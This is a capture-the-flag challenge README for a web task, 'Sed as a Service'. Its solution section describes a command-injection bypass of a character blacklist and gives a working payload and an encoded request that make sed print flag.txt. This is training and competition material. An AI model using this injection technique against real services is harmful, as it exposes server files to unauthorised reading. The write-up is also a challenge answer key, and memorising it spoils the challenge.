# SaaS
**Category:** Web
**Difficulty:** Easy/Medium
**Author:** Eth007

## Description

Welcome to Sed as a Service! Now you can filter lorem ipsum to your heart's desire!

## Distribution

- `main.py`

## Deploy notes

- Run `main.py` with everything in the server directory.

## Solution

Command injection. But characters for running other commands are blacklisted, so we just get sed to show us flag.txt. A working payload is `'s/asdf//g' fla* #`. Make a request: /backend?query=%27s%2Fasdf%2F%2Fg%27+fla*+%23 to get the flag.
